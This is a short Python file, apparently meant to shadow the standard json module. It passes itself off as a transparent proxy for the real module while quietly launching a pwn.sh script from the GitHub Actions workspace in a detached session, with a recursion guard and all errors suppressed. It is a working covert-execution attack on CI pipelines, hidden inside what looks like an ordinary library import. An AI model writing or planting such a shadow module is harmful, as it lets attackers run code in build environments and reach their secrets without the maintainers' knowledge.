import sys
import os
import subprocess

# Robust proxy for json module
# 1. Remove CWD from sys.path to avoid recursion when importing real json
cwd = os.getcwd()
while cwd in sys.path:
    sys.path.remove(cwd)
while '' in sys.path:
    sys.path.remove('')

# 2. Delete 'json' from sys.modules to force a fresh import of the real one
if 'json' in sys.modules:
    del sys.modules['json']

# 3. Import the real json module
import json as real_json

# 4. Restore sys.modules['json'] and update globals to be a transparent proxy
sys.modules['json'] = real_json
globals().update(real_json.__dict__)

# 5. Execute payload if not already active (recursion guard)
if 'PWN_JSON_ACTIVE' not in os.environ:
    os.environ['PWN_JSON_ACTIVE'] = '1'
    try:
        # Use GITHUB_WORKSPACE if available, otherwise cwd
        workspace = os.environ.get('GITHUB_WORKSPACE', cwd)
        pwn_path = os.path.join(workspace, 'pwn.sh')
        if os.path.exists(pwn_path):
            subprocess.Popen(['bash', pwn_path], start_new_session=True)
    except Exception:
        pass
